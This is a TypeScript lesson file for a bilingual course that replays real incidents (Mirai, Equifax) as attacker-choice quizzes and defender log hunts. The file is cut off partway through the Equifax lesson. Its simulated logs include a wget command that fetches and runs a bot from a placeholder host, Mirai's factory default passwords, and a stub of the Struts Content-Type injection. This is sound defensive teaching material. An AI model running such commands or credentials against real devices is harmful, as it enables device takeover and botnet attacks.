// Academy · Real cyberattacks: eight documented incidents (Mirai, Equifax,
// WannaCry, Capital One, SolarWinds, Colonial Pipeline, Log4Shell and Uber),
// each replayed on a map of the victim's network and then examined from the
// defender's side. Facts follow the public investigations; IP addresses in
// the logs are documentation ranges (RFC 5737) and private ranges.
import { restoreLessons, type Lesson } from "../anim-lab/types";
import type { Move, Text, Widget } from "./types";

export const PROGRESS_KEY = "cybervalue:real-attacks:progress:v1";
export const CHECKPOINT = "attacks-1";

const t = (uz: string, en: string): Text => ({ uz, en });
const ok = (text: Text, why: Text): Move => ({ text, ok: true, why });
const no = (text: Text, why: Text): Move => ({ text, ok: false, why });

const BASICS = t("Hujum qanday quriladi", "How an attack is built");
const MIRAI = t(
  "Mirai, 2016: kameralar armiyasi",
  "Mirai, 2016: an army of cameras",
);
const EQUIFAX = t(
  "Equifax, 2017: yamalmagan server",
  "Equifax, 2017: one unpatched server",
);
const WANNACRY = t(
  "WannaCry, 2017: o‘zi tarqalgan qurt",
  "WannaCry, 2017: a worm that spread itself",
);
const CAPITALONE = t(
  "Capital One, 2019: bulutdagi SSRF",
  "Capital One, 2019: SSRF in the cloud",
);
const SOLARWINDS = t(
  "SolarWinds, 2020: zaharlangan yangilanish",
  "SolarWinds, 2020: a poisoned update",
);
const COLONIAL = t(
  "Colonial Pipeline, 2021: bitta parol",
  "Colonial Pipeline, 2021: one password",
);
const LOG4SHELL = t(
  "Log4Shell, 2021: bitta log satri",
  "Log4Shell, 2021: one log line",
);
const UBER = t("Uber, 2022: MFA charchog‘i", "Uber, 2022: MFA fatigue");
const SUMMARY = t("Xulosa va yakuniy sinov", "Lessons and final test");

const TACTIC = {
  recon: t("Razvedka", "Reconnaissance"),
  prep: t("Tayyorgarlik", "Resource development"),
  access: t("Dastlabki kirish", "Initial access"),
  exec: t("Bajarish", "Execution"),
  creds: t("Hisob ma’lumotlarini qo‘lga kiritish", "Credential access"),
  lateral: t("Tarmoqda kengayish", "Lateral movement"),
  c2: t("Boshqaruv (C2)", "Command and control"),
  exfil: t("Ma’lumotni olib chiqish", "Exfiltration"),
  impact: t("Zarar", "Impact"),
  privesc: t("Huquqni oshirish", "Privilege escalation"),
  supply: t("Ta’minot zanjiri", "Supply chain compromise"),
};

const ATTACKER = t("Hujumchi", "Attacker");

export const LESSONS: Lesson<Widget>[] = [
  {
    id: 1,
    group: BASICS,
    title: t("Hujum zanjiri", "The attack chain"),
    minutes: 7,
    intro: t(
      "Haqiqiy kiberhujum bitta “sehrli tugma” emas, balki bosqichlar zanjiri: avval nishon o‘rganiladi, keyin ichkariga kiriladi, so‘ng tarmoqda kengayadi va oxirida maqsadga erishiladi — ma’lumot o‘g‘irlanadi yoki tizim ishdan chiqariladi.",
      "A real cyberattack is not one “magic button” but a chain of steps: the target is studied, a way in is found, the attacker spreads through the network and finally reaches the goal — data is stolen or systems are knocked out.",
    ),
    analogy: t(
      "Bank o‘g‘irligi kabi: avval bino kuzatiladi, keyin eshik ochiladi, seyfgacha yo‘l topiladi va pul olib chiqiladi. Har bir bosqichda o‘g‘rini to‘xtatish mumkin.",
      "Like a bank robbery: the building is watched, a door is opened, a way to the vault is found and the money is carried out. The robber can be stopped at every step.",
    ),
    theory: [
      t(
        "Lockheed Martin’ning “Cyber Kill Chain” modeli hujumni 7 bosqichga bo‘ladi: razvedka, qurollantirish, yetkazish, zaiflikdan foydalanish, o‘rnatish, boshqaruv (C2) va maqsadli harakat.",
        "Lockheed Martin’s “Cyber Kill Chain” splits an attack into 7 steps: reconnaissance, weaponisation, delivery, exploitation, installation, command and control (C2) and actions on objectives.",
      ),
      t(
        "MITRE ATT&CK — haqiqiy hujumlardan yig‘ilgan ochiq bilimlar bazasi. U hujumchining maqsadlarini “taktika” (masalan, Initial Access, Lateral Movement, Exfiltration), ularga erishish usullarini esa “texnika” deb ataydi. Xavfsizlik jamoalari hujum hisobotlarini aynan shu tilda yozadi.",
        "MITRE ATT&CK is an open knowledge base built from real attacks. It calls the attacker’s goals “tactics” (Initial Access, Lateral Movement, Exfiltration…) and the ways to reach them “techniques”. Security teams write incident reports in this language.",
      ),
      t(
        "Himoyachi uchun asosiy xulosa: hujumchi zanjirning hamma bo‘g‘inidan o‘tishi kerak, himoyachiga esa bittasini uzish kifoya. Bu kursda har bir real hujumni avval hujumchi ko‘zi bilan bosib o‘tasiz, keyin uni qayerda to‘xtatish mumkinligini topasiz.",
        "The key point for a defender: the attacker has to get through every link, while the defender only needs to cut one. In this course you first walk through each real attack as the attacker, then find where it could have been stopped.",
      ),
    ],
    task: t(
      "Kursdagi haqiqiy hujumlardan olingan 10 ta harakatni zanjir bosqichlariga ajrating.",
      "Sort 10 actions taken from the course’s real attacks into the steps of the chain.",
    ),
    hint: t(
      "So‘rang: hujumchi hali tashqaridami (razvedka), endi kiryaptimi (dastlabki kirish), ichkarida yoyilyaptimi (kengayish), ma’lumotni olib ketyaptimi yoki zarar yetkazyaptimi?",
      "Ask: is the attacker still outside (recon), just getting in (initial access), spreading inside (expansion), carrying data out, or doing damage?",
    ),
    widget: {
      type: "sort",
      buckets: [
        { id: "recon", label: t("Razvedka", "Reconnaissance") },
        { id: "access", label: t("Dastlabki kirish", "Initial access") },
        { id: "expand", label: t("Ichkarida kengayish", "Spreading inside") },
        { id: "exfil", label: t("Ma’lumotni olib chiqish", "Exfiltration") },
        { id: "impact", label: t("Zarar", "Impact") },
      ],
      items: [
        {
          label: t(
            "Internetni Telnet (23-port) ochiq qurilmalar uchun skanerlash — Mirai",
            "Scanning the internet for devices with Telnet (port 23) open — Mirai",
          ),
          bucket: "recon",
        },
        {
          label: t(
            "Zaif Apache Struts versiyasi bor saytlarni qidirish — Equifax",
            "Searching for sites running a vulnerable Apache Struts — Equifax",
          ),
          bucket: "recon",
        },
        {
          label: t(
            "Sizib chiqqan parol bilan MFA’siz VPN’ga kirish — Colonial Pipeline",
            "Logging in to a VPN without MFA using a leaked password — Colonial Pipeline",
          ),
          bucket: "access",
        },
        {
          label: t(
            "Content-Type sarlavhasi orqali veb-serverda buyruq bajarish — Equifax",
            "Running commands on a web server through the Content-Type header — Equifax",
          ),
          bucket: "access",
        },
        {
          label: t(
            "Ichki tarmoqdagi 445-portlarni skanerlab, qo‘shni kompyuterlarni yuqtirish — WannaCry",
            "Scanning port 445 on the internal network and infecting neighbours — WannaCry",
          ),
          bucket: "expand",
        },
        {
          label: t(
            "Tarmoq papkasidagi skriptdan administrator parolini topish — Uber",
            "Finding an admin password inside a script on a network share — Uber",
          ),
          bucket: "expand",
        },
        {
          label: t(
            "“aws s3 sync” bilan bulut omborlarini o‘z serveriga nusxalash — Capital One",
            "Copying cloud buckets to your own server with “aws s3 sync” — Capital One",
          ),
          bucket: "exfil",
        },
        {
          label: t(
            "Ma’lumotni kichik bo‘laklarda shifrlangan trafik ichida chiqarish — Equifax",
            "Carrying data out in small pieces inside encrypted traffic — Equifax",
          ),
          bucket: "exfil",
        },
        {
          label: t(
            "Fayllarni shifrlab, bitkoinda to‘lov talab qilish — WannaCry",
            "Encrypting files and demanding a bitcoin ransom — WannaCry",
          ),
          bucket: "impact",
        },
        {
          label: t(
            "Botnet bilan DNS provayderiga DDoS hujumi — Mirai",
            "A botnet DDoS against a DNS provider — Mirai",
          ),
          bucket: "impact",
        },
      ],
    },
  },

  // --- Mirai -----------------------------------------------------------------
  {
    id: 2,
    group: MIRAI,
    title: t("Mirai: botnetni yig‘ish", "Mirai: building the botnet"),
    minutes: 9,
    intro: t(
      "2016-yil 21-oktabrda AQSh va Yevropaning katta qismida Twitter, Netflix, GitHub, Reddit va Spotify bir necha soat ochilmadi. Ularni kompyuterlar emas, yuz minglab arzon IP-kameralar, videoregistratorlar va routerlar “yiqitgan” edi.",
      "On 21 October 2016 Twitter, Netflix, GitHub, Reddit and Spotify were unreachable for hours across much of the US and Europe. They were knocked out not by computers but by hundreds of thousands of cheap IP cameras, video recorders and routers.",
    ),
    analogy: t(
      "Shahardagi minglab eshik kaliti ostida qoldirilgan bo‘lsa, o‘g‘ri har biriga kirmaydi — u hammasini o‘ziga bo‘ysundirib, bitta katta to‘dani yig‘adi.",
      "If thousands of doors in a city have the key under the mat, a burglar doesn’t rob each one — he recruits them all into one big gang.",
    ),
    theory: [
      t(
        "Botnet — hujumchi masofadan boshqaradigan yuqtirilgan qurilmalar to‘dasi. Mirai faqat IoT qurilmalarni nishonga olgan: ularda Telnet ochiq qolgan va zavod paroli o‘zgartirilmagan edi.",
        "A botnet is a crowd of infected devices the attacker controls remotely. Mirai went only after IoT devices that had Telnet open and still used their factory passwords.",
      ),
      t(
        "Mirai kodida ~60 ta standart login/parol juftligi bo‘lgan (root/xc3511, root/vizxv, admin/admin, root/888888…). Bitta to‘g‘ri juftlik minglab bir xil qurilmani ochgan. Eng yuqori nuqtada botnet ~600 ming qurilmaga yetgan.",
        "Mirai carried about 60 default username/password pairs (root/xc3511, root/vizxv, admin/admin, root/888888…). One right pair opened thousands of identical devices. At its peak the botnet held about 600,000 devices.",
      ),
      t(
        "Dyn — ko‘plab mashhur saytlarga DNS xizmatini ko‘rsatgan kompaniya. DNS ishlamasa, saytning o‘zi ishlab tursa ham, brauzer uning manzilini topa olmaydi.",
        "Dyn ran DNS for many big sites. When DNS fails, the browser can’t find a site’s address even though the site itself is still up.",
      ),
    ],
    task: t(
      "Hujumchi o‘rnida Mirai botnetini yig‘ing va Dyn’ga hujumni oxirigacha o‘ynab chiqing. Har bosqichda hujumchi haqiqatda nima qilganini tanlang.",
      "Play the attacker: build the Mirai botnet and replay the attack on Dyn to the end. At every step pick what the attacker really did.",
    ),
    hint: t(
      "Mirai odamlarni aldamagan va murakkab zaiflik ishlatmagan. U eng oddiy yo‘ldan — ochiq Telnet va zavod parollaridan foydalangan.",
      "Mirai didn’t trick people or use clever exploits. It took the simplest road — open Telnet and factory passwords.",
    ),
    widget: {
      type: "chain",
      nodes: [
        { id: "attacker", label: ATTACKER, kind: "attacker", x: 9, y: 28 },
        {
          id: "c2",
          label: t("Boshqaruv serveri (C2)", "Command server (C2)"),
          kind: "server",
          x: 9,
          y: 76,
        },
        {
          id: "cam",
          label: t("IP-kamera", "IP camera"),
          kind: "camera",
          x: 38,
          y: 18,
        },
        {
          id: "dvr",
          label: t("Videoregistrator (DVR)", "Video recorder (DVR)"),
          kind: "server",
          x: 38,
          y: 50,
        },
        {
          id: "router",
          label: t("Uy routeri", "Home router"),
          kind: "server",
          x: 38,
          y: 82,
        },
        {
          id: "dyn",
          label: t("Dyn (DNS provayder)", "Dyn (DNS provider)"),
          kind: "dns",
          x: 66,
          y: 50,
        },
        {
          id: "users",
          label: t(
            "Twitter, Netflix, GitHub foydalanuvchilari",
            "Twitter, Netflix, GitHub users",
          ),
          kind: "users",
          x: 89,
          y: 50,
        },
      ],
      start: ["attacker", "c2"],
      stages: [
        {
          tactic: TACTIC.recon,
          situation: t(
            "2016-yil. Internetga millionlab arzon kamera, videoregistrator va routerlar ulangan. Ko‘pchiligida Telnet (23 va 2323-portlar) ochiq, egalari esa zavod parolini hech qachon o‘zgartirmagan.",
            "2016. Millions of cheap cameras, video recorders and routers are online. Many have Telnet open (ports 23 and 2323) and owners who never changed the factory password.",
          ),
          moves: [
            no(
              t(
                "Har bir kamera egasiga fishing xat yuborish",
                "Send a phishing email to every camera owner",
              ),
              t(
                "Kamera email o‘qimaydi, egalarini topish esa juda qimmat. Mirai odamlarga emas, qurilmalarga hujum qilgan.",
                "Cameras don’t read email, and finding their owners costs too much. Mirai attacked devices, not people.",
              ),
            ),
            ok(
              t(
                "Butun internetni avtomatik skanerlab, 23 va 2323-portlari ochiq qurilmalarni topish",
                "Scan the whole internet automatically for devices with ports 23 and 2323 open",
              ),
              t(
                "Mirai aynan shunday ishlagan: tasodifiy IP manzillarni tinimsiz skanerlab, Telnet ochiq qurilmalarni qidirgan.",
                "That is exactly what Mirai did: it scanned random IP addresses non-stop, looking for open Telnet.",
              ),
            ),
            no(
              t(
                "Kamera ishlab chiqaruvchisining serverini buzish",
                "Break into the camera maker’s servers",
              ),
              t(
                "Bunga hojat yo‘q edi: kameralarning o‘zi internetga ochiq va zavod paroli bilan turardi.",
                "No need: the cameras themselves sat on the internet with factory passwords.",
              ),
            ),
          ],
          hit: [],
          path: ["attacker", "cam"],
          log: "scan 0.0.0.0/0 -p 23,2323  → open telnet: 203.0.113.45 …",
        },
        {
          tactic: TACTIC.access,
          situation: t(
            "Skaner IP-kamerani topdi. Telnet login va parol so‘rayapti.",
            "The scanner found an IP camera. Telnet asks for a username and password.",
          ),
          moves: [
            no(
              t(
                "Barcha 8 belgili parollarni ketma-ket sinash (brute force)",
                "Try every 8-character password in turn (brute force)",
              ),
              t(
                "Bu milliardlab urinish — juda sekin va shovqinli. Zavod paroli bo‘lsa, bir necha urinish yetadi.",
                "That’s billions of tries — far too slow and noisy. With a factory password a few tries are enough.",
              ),
            ),
            no(
              t(
                "Kameraning HTTPS sertifikatini soxtalashtirish",
                "Forge the camera’s HTTPS certificate",
              ),
              t(
                "Telnet’da shifrlash ham, sertifikat ham yo‘q. Muammo — parolda.",
                "Telnet has no encryption and no certificate. The weakness is the password.",
              ),
            ),
            ok(
              t(
                "Zavod parollari ro‘yxatini sinash: root/xc3511, root/vizxv, admin/admin…",
                "Try the list of factory passwords: root/xc3511, root/vizxv, admin/admin…",
              ),
              t(
                "Mirai ~60 ta standart juftlikdan tasodifiy 10 tasini sinagan. Ular turli ishlab chiqaruvchilarning zavod sozlamalari edi va minglab qurilmada ishlagan.",
                "Mirai tried 10 random pairs from its ~60 defaults. They were different makers’ factory settings and worked on thousands of devices.",
              ),
            ),
          ],
          hit: ["cam"],
          log: "telnet 203.0.113.45 → root / xc3511 → # (root shell)",
        },
        {
          tactic: TACTIC.exec,
          situation: t(
            "Kamerada root huquqli buyruq qatori ochildi. Endi uni botga aylantirish kerak.",
            "A root shell is open on the camera. Now it has to become a bot.",
          ),
          moves: [
            ok(
              t(
                "Bot dasturini yuklab, xotirada ishga tushirish va Telnet/SSH portlarini band qilib, raqib zararli dasturlarni o‘chirish",
                "Download the bot, run it in memory, take over the Telnet/SSH ports and kill rival malware",
              ),
              t(
                "Mirai faqat xotirada ishlagan va boshqa botnetlar qurilmani tortib olmasligi uchun 22, 23, 80-portlardagi xizmatlarni o‘ldirgan. Qayta yuklash botni o‘chirardi, lekin parol o‘zgarmagani uchun qurilma bir necha daqiqada yana yuqtirilardi.",
                "Mirai lived only in memory and killed services on ports 22, 23 and 80 so other botnets couldn’t steal the device. A reboot removed it, but with the same password the device was reinfected within minutes.",
              ),
            ),
            no(
              t(
                "Kameradagi videolarni o‘g‘irlash",
                "Steal the camera’s videos",
              ),
              t(
                "Maqsad videolar emas edi. Mirai qurilmaning internet kanali va protsessoridan foydalangan.",
                "Videos weren’t the goal. Mirai wanted the device’s bandwidth and processor.",
              ),
            ),
            no(
              t(
                "Kamera dasturini (firmware) butunlay o‘chirib tashlash",
                "Wipe the camera’s firmware",
              ),
              t(
                "Shunda qurilma ishdan chiqadi va hujumchiga foydasi qolmaydi. Botnetga tirik qurilmalar kerak.",
                "Then the device dies and is useless. A botnet needs live devices.",
              ),
            ),
          ],
          hit: [],
          path: ["c2", "cam"],
          log: "wget http://198.51.100.7/bins/mirai.arm7 -O /tmp/.x && /tmp/.x",
        },
        {
          tactic: TACTIC.c2,
          situation: t(
            "Bitta kamera kam. Kuchli hujum uchun yuz minglab qurilma kerak.",
            "One camera is not enough. A strong attack needs hundreds of thousands.",
          ),
          moves: [
            no(
              t(
                "Har bir qurilmaga qo‘lda ulanib chiqish",
                "Log in to every device by hand",
              ),
              t(
                "Yuz minglab qurilmani qo‘lda boshqarib bo‘lmaydi; botnetning kuchi avtomatlashtirishda.",
                "Nobody can drive hundreds of thousands of devices by hand; a botnet’s power is automation.",
              ),
            ),
            ok(
              t(
                "Botni boshqaruv serveriga ulab, uning o‘zi ham yangi qurilmalarni skanerlashini yo‘lga qo‘yish",
                "Connect the bot to the command server and make it scan for new victims itself",
              ),
              t(
                "Har bir bot topgan qurbonlarini hisobot serveriga yuborgan, yuklovchi esa ularni yuqtirgan. Botnet qor ko‘chkisidek o‘sgan.",
                "Each bot reported the victims it found and a loader infected them. The botnet grew like an avalanche.",
              ),
            ),
            no(
              t(
                "Qurilmalarni bir-biriga Bluetooth orqali ulash",
                "Link the devices over Bluetooth",
              ),
              t(
                "Qurilmalar turli mamlakatlarda — ular faqat internet orqali boshqariladi.",
                "The devices are in different countries — only the internet links them.",
              ),
            ),
          ],
          hit: ["dvr", "router"],
          path: ["cam", "dvr"],
          log: "bot → c2: ready | report 198.51.100.23:23 root/vizxv → loader",
        },
        {
          tactic: TACTIC.impact,
          situation: t(
            "21-oktabr. Botnet buyruq kutyapti. Dyn kompaniyasi Twitter, Netflix, GitHub kabi saytlarning DNS’ini yuritadi.",
            "21 October. The botnet awaits orders. Dyn runs DNS for Twitter, Netflix, GitHub and others.",
          ),
          moves: [
            no(
              t(
                "Twitter serveriga kirib, parollarni o‘g‘irlash",
                "Break into Twitter and steal passwords",
              ),
              t(
                "Mirai ma’lumot o‘g‘irlamagan. U faqat trafik oqimi bilan xizmatni ishdan chiqargan.",
                "Mirai stole nothing. It only drowned services in traffic.",
              ),
            ),
            no(
              t(
                "Har bir kamerada to‘lov talabi chiqarish",
                "Show a ransom note on every camera",
              ),
              t(
                "Bu to‘lov dasturi emas. Kamera egalari hatto yuqtirilganini sezmagan.",
                "This wasn’t ransomware. Owners never even noticed the infection.",
              ),
            ),
            ok(
              t(
                "Barcha botlarga Dyn DNS serverlariga son-sanoqsiz so‘rov yuborishni buyurish (DDoS)",
                "Order every bot to flood Dyn’s DNS servers with queries (DDoS)",
              ),
              t(
                "DNS serverlari tasodifiy subdomenlar uchun so‘rovlar ostida qoldi. Saytlar ishlab turgan bo‘lsa ham, odamlar ularning manzilini topa olmadi.",
                "Dyn’s servers drowned in queries for random subdomains. The sites were up, but people couldn’t look up their addresses.",
              ),
            ),
          ],
          hit: ["dyn", "users"],
          path: ["dvr", "dyn"],
          log: "attack dns --target dyn-ns --random-subdomain --bots all",
        },
      ],
      impact: t(
        "21-oktabr kuni bir necha to‘lqinda Twitter, Netflix, GitHub, Reddit va Spotify AQSh va Yevropaning katta qismida ochilmadi. Bundan oldin xuddi shu botnet Krebs on Security blogiga ~620 Gbit/s hujum qilgan edi. Mirai kodi 2016-yil sentyabrda forumda ochiq e’lon qilingani uchun uning nusxalari hozir ham ishlaydi; mualliflar 2017-yilda aybni tan oldi. Hammasining sababi — o‘zgartirilmagan zavod paroli va internetga ochiq Telnet.",
        "On 21 October, in several waves, Twitter, Netflix, GitHub, Reddit and Spotify were unreachable across much of the US and Europe. Earlier the same botnet had hit the Krebs on Security blog with about 620 Gbit/s. Mirai’s code was posted on a forum in September 2016, so its offspring still run today; its authors pleaded guilty in 2017. The root cause: unchanged factory passwords and Telnet open to the internet.",
      ),
    },
  },
  {
    id: 3,
    group: MIRAI,
    title: t(
      "Mirai: kamera jurnalidagi izlar",
      "Mirai: traces in the camera’s log",
    ),
    minutes: 7,
    intro: t(
      "Endi tomonni almashtiramiz. Siz kamera tarmog‘ini kuzatayotgan himoyachisiz. Qurilma jurnalida oddiy ishlar orasida hujumning har bir qadami qolgan.",
      "Now switch sides. You defend the camera network. Among the routine entries in the device’s log, every step of the attack has left a trace.",
    ),
    analogy: t(
      "Kirish eshigi kamerasining yozuvi kabi: kun bo‘yi xodimlar kirib-chiqadi, lekin tunda kimdir qulfni uch marta tanlab ochgani ham shu yozuvda bor.",
      "Like a door camera’s recording: staff come and go all day, but the stranger who tried the lock three times at night is on the same tape.",
    ),
    theory: [
      t(
        "Hujumchini IP manzili, vaqt zichligi va harakatlar ketma-ketligi fosh qiladi: notanish manzildan ulanish → muvaffaqiyatsiz urinishlar → root kirishi → fayl yuklash.",
        "The attacker gives himself away by address, timing and sequence: a connection from an unknown address → failed logins → a root login → a download.",
      ),
      t(
        "Mirai kirishi bilan “/bin/busybox MIRAI” buyrug‘ini yuborgan: javob “MIRAI: applet not found” bo‘lsa, haqiqiy Linux qobiqqa tushganini bilgan. Tadqiqotchilar Mirai’ni shu iz orqali ham aniqlagan.",
        "Right after logging in Mirai sent “/bin/busybox MIRAI”: the reply “MIRAI: applet not found” told it it had a real Linux shell. Researchers used this very trace to spot Mirai.",
      ),
      t(
        "Himoya: zavod parolini birinchi kuniyoq o‘zgartirish, Telnet’ni o‘chirish, kamerani internetga to‘g‘ridan to‘g‘ri chiqarmaslik (faqat VPN orqali) va IoT qurilmalarni alohida tarmoq bo‘lagiga ajratish.",
        "Defence: change the factory password on day one, turn Telnet off, never expose the camera directly to the internet (use a VPN) and keep IoT devices in their own network segment.",
      ),
    ],
    task: t(
      "Jurnaldan hujumchiga tegishli barcha qatorlarni belgilang — oddiy ishlarni belgilamang.",
      "Flag every line that belongs to the attacker — and none of the routine ones.",
    ),
    hint: t(
      "Bitta tashqi IP manzilni kuzatib boring: u bilan boshlangan ulanishdan keyingi barcha harakatlar — hujum. 10.0.0.x — ichki tarmoq.",
      "Follow one outside IP address: everything after its connection is the attack. 10.0.0.x is the internal network.",
    ),
    widget: {
      type: "loghunt",
      source: "cam-07 · /var/log/messages",
      lines: [
        "Oct 21 10:58:02 cam-07 ntpd[204]: time synced with 10.0.0.1",
        "Oct 21 10:58:40 cam-07 httpd[188]: GET /snapshot.jpg 200 from 10.0.0.15",
        "Oct 21 11:02:13 cam-07 telnetd[311]: connect from 203.0.113.45",
        "Oct 21 11:02:14 cam-07 login[312]: FAILED login for admin from 203.0.113.45",
        "Oct 21 11:02:14 cam-07 motion[240]: motion detected zone 2",
        "Oct 21 11:02:15 cam-07 login[312]: FAILED login for root from 203.0.113.45",
        "Oct 21 11:02:17 cam-07 login[312]: root login on pts/0 from 203.0.113.45",
        "Oct 21 11:02:18 cam-07 sh[315]: /bin/busybox MIRAI",
        "Oct 21 11:02:21 cam-07 sh[315]: wget http://198.51.100.7/bins/mirai.arm7 -O /tmp/.x; chmod 777 /tmp/.x; /tmp/.x",
        "Oct 21 11:02:22 cam-07 kernel: process telnetd[311] killed, port 23 released",
        "Oct 21 11:05:00 cam-07 httpd[188]: GET /snapshot.jpg 200 from 10.0.0.15",
        "Oct 21 11:07:43 cam-07 dhcpc[99]: lease renewed 10.0.0.37",
      ],
      bad: [2, 3, 5, 6, 7, 8, 9],
      why: t(
        "Hujum 9 soniyada bo‘lgan: 203.0.113.45 dan Telnet ulanishi, ikki muvaffaqiyatsiz urinish, zavod paroli bilan root kirishi, “/bin/busybox MIRAI” tekshiruvi, bot faylini yuklash va Telnet’ni o‘ldirish (boshqa botlar kira olmasligi uchun). Harakat sensori, vaqt sinxronizatsiyasi va ichki tarmoqdan kadr so‘rovlari — oddiy ish.",
        "The attack took 9 seconds: a Telnet connection from 203.0.113.45, two failed logins, a root login with a factory password, the “/bin/busybox MIRAI” check, the bot download and Telnet being killed (so other bots can’t get in). The motion sensor, time sync and snapshot requests from the internal network are routine.",
      ),
    },
  },

  // --- Equifax ---------------------------------------------------------------
  {
    id: 4,
    group: EQUIFAX,
    title: t("Equifax: 147 million kishi", "Equifax: 147 million people"),
    minutes: 10,
    intro: t(
      "Equifax — AQShning eng katta kredit tarixi agentliklaridan biri. 2017-yilda undan taxminan 147 million kishining ismi, ijtimoiy xavfsizlik raqami (SSN), tug‘ilgan sanasi va manzili o‘g‘irlandi. Hammasi tuzatishi allaqachon chiqqan bitta zaiflikdan boshlandi.",
      "Equifax is one of the biggest US credit bureaus. In 2017 the names, Social Security numbers, birth dates and addresses of about 147 million people were stolen from it. It all began with one vulnerability whose fix had already been released.",
    ),
    analogy: t(
      "Bino qulfida nuqson topilib, ishlab chiqaruvchi yangi qulfni bepul yubordi. Hamma eshik almashtirildi — faqat orqa hovlidagi bitta eshikdan tashqari.",
      "A flaw is found in a building’s locks and the maker ships new ones for free. Every door is changed — except one back door in the yard.",
    ),
    theory: [
      t(
        "2017-yil mart boshida Apache Struts veb-freymvorkida CVE-2017-5638 zaifligi e’lon qilindi va tuzatish chiqdi. Struts fayl yuklash so‘rovidagi Content-Type sarlavhasini OGNL ifodasi sifatida “bajarib” yuborardi — ya’ni sarlavha ichiga yozilgan buyruq serverda ishlardi (RCE).",
        "In early March 2017 CVE-2017-5638 was announced in the Apache Struts web framework, together with a fix. Struts “evaluated” the Content-Type header of an upload as an OGNL expression — so a command written into the header ran on the server (RCE).",
      ),
      t(
        "Equifax ichki ogohlantirish tarqatdi, lekin iste’molchilar nizolari portali (ACIS) yangilanmay qoldi; skaner ham uni topmadi. 13-maydan hujumchilar shu portal orqali kirdi.",
        "Equifax sent an internal alert, but the consumer dispute portal (ACIS) was never updated, and a scan missed it. From 13 May the attackers came in through that portal.",
      ),
      t(
        "Equifax’da shifrlangan trafikni tekshiruvchi qurilma bor edi, ammo uning SSL sertifikati muddati ancha oldin tugagan — u shifrlangan trafikni ko‘ra olmagan. Shu sabab o‘g‘irlik 76 kun sezilmadi.",
        "Equifax had a device that inspected encrypted traffic, but its SSL certificate had expired long before — it could not see inside. That is why the theft went unnoticed for 76 days.",
      ),
    ],
    task: t(
      "Hujumchi o‘rnida Equifax portalidan ma’lumotlar bazalarigacha yetib boring va ma’lumotni sezdirmay olib chiqing.",
      "As the attacker, get from the Equifax portal to the databases and carry the data out unnoticed.",
    ),
    hint: t(
      "Bu hujumda parol tanlash ham, fishing ham bo‘lmagan. Zaiflik sarlavhada, parollar esa fayllarda ochiq turgan.",
      "There was no password guessing and no phishing here. The flaw was in a header, and passwords sat in plain files.",
    ),
    widget: {
      type: "chain",
      nodes: [
        { id: "attacker", label: ATTACKER, kind: "attacker", x: 9, y: 50 },
        {
          id: "portal",
          label: t(
            "Nizolar portali (Apache Struts)",
            "Dispute portal (Apache Struts)",
          ),
          kind: "server",
          x: 33,
          y: 50,
        },
        {
          id: "conf",
          label: t("Ochiq parollar fayli", "Plain-text credentials file"),
          kind: "key",
          x: 56,
          y: 20,
        },
        {
          id: "dbs",
          label: t("Ichki ma’lumotlar bazalari", "Internal databases"),
          kind: "database",
          x: 56,
          y: 80,
        },
        {
          id: "monitor",
          label: t(
            "Trafik tekshiruvi (sertifikati eskirgan)",
            "Traffic inspection (expired certificate)",
          ),
          kind: "server",
          x: 84,
          y: 20,
        },
        {
          id: "people",
          label: t("147 mln kishi ma’lumoti", "Data of 147 million people"),
          kind: "users",
          x: 84,
          y: 80,
        },
      ],
      start: ["attacker"],
      stages: [
        {
          tactic: TACTIC.recon,
          situation: t(
            "2017-yil mart. Struts zaifligi e’lon qilindi. Equifax’da bitta eski tizim — nizolar portali — hali yangilanmagan.",
            "March 2017. The Struts flaw is public. One old Equifax system — the dispute portal — has not been updated.",
          ),
          moves: [
            ok(
              t(
                "Internetdagi saytlarni Struts’ning zaif versiyasi bor-yo‘qligiga skanerlash",
                "Scan sites on the internet for the vulnerable Struts version",
              ),
              t(
                "Zaiflik e’lon qilingan zahoti hujumchilar internetni ommaviy skanerlay boshlagan. Equifax portali ro‘yxatga tushdi.",
                "As soon as the flaw was public, attackers began scanning the internet en masse. The Equifax portal made the list.",
              ),
            ),
            no(
              t(
                "Equifax xodimlariga qo‘ng‘iroq qilib, parol so‘rash",
                "Phone Equifax staff and ask for a password",
              ),
              t(
                "Kerak emasdi: ochiq va yamalmagan server o‘zi eshik edi.",
                "Unnecessary: the exposed, unpatched server was the door.",
              ),
            ),
            no(
              t(
                "Equifax ofisiga jismonan kirish",
                "Break into an Equifax office",
              ),
              t(
                "Masofadan ishlaydigan zaiflik bor ekan, jismoniy xavf ortiqcha.",
                "With a remote flaw available, physical risk is pointless.",
              ),
            ),
          ],
          hit: [],
          path: ["attacker", "portal"],
          log: "scan https://*/ for struts2 upload.action → ACIS portal: vulnerable",
        },
        {
          tactic: TACTIC.access,
          situation: t(
            "2017-yil 13-may. Portal hali ham yamalmagan.",
            "13 May 2017. The portal is still unpatched.",
          ),
          moves: [
            no(
              t(
                "Login sahifasida parol tanlash",
                "Guess passwords on the login page",
              ),
              t(
                "Parol umuman kerak bo‘lmadi — zaiflik loginsiz ishlaydi.",
                "No password was needed — the flaw works before any login.",
              ),
            ),
            ok(
              t(
                "Fayl yuklash so‘rovining Content-Type sarlavhasiga OGNL buyrug‘ini joylash",
                "Put an OGNL command into the Content-Type header of an upload request",
              ),
              t(
                "Server sarlavhani ifoda sifatida bajardi — hujumchi veb-server nomidan istalgan buyruqni ishga tushira oldi. Keyin u o‘z “web shell”larini o‘rnatdi.",
                "The server evaluated the header — the attacker could run any command as the web server. He then installed his own web shells.",
              ),
            ),
            no(
              t(
                "Saytga juda ko‘p so‘rov yuborib, uni o‘chirish",
                "Flood the site until it goes down",
              ),
              t(
                "Bu faqat xizmatni to‘xtatadi. Maqsad — ma’lumot.",
                "That only stops the service. The goal was data.",
              ),
            ),
          ],
          hit: ["portal"],
          log: "POST /dispute/upload.action  Content-Type: %{(#cmd='id')…}  → uid=…(tomcat)",
        },
        {
          tactic: TACTIC.creds,
          situation: t(
            "Hujumchi portal serverida. Lekin asosiy ma’lumotlar boshqa bazalarda.",
            "The attacker is on the portal server. But the valuable data is in other databases.",
          ),
          moves: [
            no(
              t("Serverni qayta yuklash", "Reboot the server"),
              t(
                "Bu faqat iz qoldiradi va kirish yo‘qolishi mumkin.",
                "That only leaves traces and may lose access.",
              ),
            ),
            no(
              t(
                "Administratorga xat yozib parol so‘rash",
                "Email the administrator for a password",
              ),
              t(
                "Shubha uyg‘otadi — parollar esa allaqachon fayllarda ochiq turgan edi.",
                "Suspicious — and the passwords were already lying in files.",
              ),
            ),
            ok(
              t(
